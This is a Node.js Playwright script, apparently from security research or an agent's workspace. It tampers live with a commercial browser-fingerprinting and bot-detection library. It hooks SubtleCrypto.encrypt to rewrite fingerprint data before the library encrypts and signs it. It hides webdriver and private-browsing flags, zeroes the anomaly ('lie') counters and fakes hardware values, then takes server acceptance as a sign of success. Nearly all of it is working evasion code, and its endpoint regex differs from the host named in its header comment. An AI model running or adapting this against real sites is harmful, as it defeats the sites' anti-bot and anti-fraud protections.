#!/usr/bin/env node
/**
 * oak-mitm-tamper.mjs — live Oak tamper round-trip.
 *
 * Loads a live Keyring Oak deployment (Spandex/etc), hooks SubtleCrypto.encrypt,
 * and rewrites the cleartext fingerprint JSON BEFORE the library seals it. The
 * library then re-ECDH/AES-GCM-seals and re-ECDSA-signs our modified bytes, so
 * the wire is internally valid; server acceptance (HTTP 200 on
 * dp.keyring.example/fp-web) is the signal that the tamper landed.
 *
 * Usage: node oak-mitm-tamper.mjs <url> <tag>
 */
import { chromium } from 'playwright';
import { mkdirSync, writeFileSync } from 'node:fs';

const target = process.argv[2] || 'https://www.spandex.example/';
const tag = process.argv[3] || 'spandex';

const INIT = `(() => {
  const SC = window.SubtleCrypto && SubtleCrypto.prototype;
  const top = window.top;
  top.__oak = top.__oak || { encrypts: [], results: [] };
  if (!SC || window.__oakHooked) return; window.__oakHooked = true;
  const realEncrypt = SC.encrypt;
  SC.encrypt = function (algo, key, data) {
    let out = data;
    try {
      if (algo && algo.name === 'AES-GCM' && data && typeof data.byteLength === 'number') {
        const bytes = new Uint8Array(data);
        let txt = ''; try { txt = new TextDecoder().decode(bytes); } catch (e) {}
        if (txt.trim().startsWith('{')) {
          const j = JSON.parse(txt);
          const before = {
            fp: j.browserFingerPrint, fpHashUsed: !!(j.hashes && j.hashes.canvas2d),
            incognito: j.incognito && j.incognito.isPrivate,
            webdriverMain: j.workers && j.workers.main && j.workers.main.navigator && j.workers.main.navigator.webdriver,
            totalLies: j.anomalies && j.anomalies.totalLies,
          };
          // 1) flip private browsing
          if (j.incognito) j.incognito.isPrivate = false;
          // 2) flip worker webdriver on all realms
          for (const k of Object.keys(j.workers || {})) {
            if (j.workers[k] && j.workers[k].navigator) j.workers[k].navigator.webdriver = false;
          }
          // 3) neutralise the internal lie-detector summary (client-asserted)
          if (j.anomalies) { j.anomalies.data = {}; j.anomalies.totalLies = 0; }
          // 4) mint a coherent fake-ish hardware concurrency + gpu
          if (j.navigator) j.navigator.hardwareConcurrency = 16;
          if (j.workers && j.workers.main && j.workers.main.navigator) j.workers.main.navigator.hardwareConcurrency = 16;
          out = new TextEncoder().encode(JSON.stringify(j));
          top.__oak.results.push({ ts: Date.now(), before, after: {
            fp: j.browserFingerPrint, incognito: j.incognito && j.incognito.isPrivate,
            webdriverMain: j.workers && j.workers.main && j.workers.main.navigator && j.workers.main.navigator.webdriver,
            hc: j.navigator && j.navigator.hardwareConcurrency,
            totalLies: j.anomalies && j.anomalies.totalLies,
          }});
        }
      }
    } catch (e) { top.__oak.results.push({ ts: Date.now(), err: String(e) }); }
    return realEncrypt.call(this, algo, key, out);
  };
})();`;

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const ctx = await browser.newContext({
  userAgent: 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  locale: 'en-US', viewport: { width: 1440, height: 900 },
});
await ctx.addInitScript({ content: INIT });
const page = await ctx.newPage();
const resp = [];
page.on('response', r => { if (/dp\.keyring\.com/.test(r.url())) { resp.push({ s: r.status(), u: r.url() }); console.log('FP-WEB RESP', r.status(), r.url().slice(0, 100)); } });
try { await page.goto(target, { waitUntil: 'domcontentloaded', timeout: 60000 }); } catch (e) { console.log('goto:', e.message.slice(0, 160)); }
await page.waitForTimeout(15000);
const results = await page.evaluate(() => window.__oak?.results || []).catch(() => []);
mkdirSync('/tmp/opencode/oak/results', { recursive: true });
const out = `/tmp/opencode/oak/results/${tag}-tamper-${Date.now()}.json`;
writeFileSync(out, JSON.stringify({ target, resp, results }, null, 2));
console.log('tamper events:', results.length);
for (const r of results) console.log(JSON.stringify(r));
console.log('fp-web responses:', JSON.stringify(resp));
console.log('wrote', out);
await browser.close();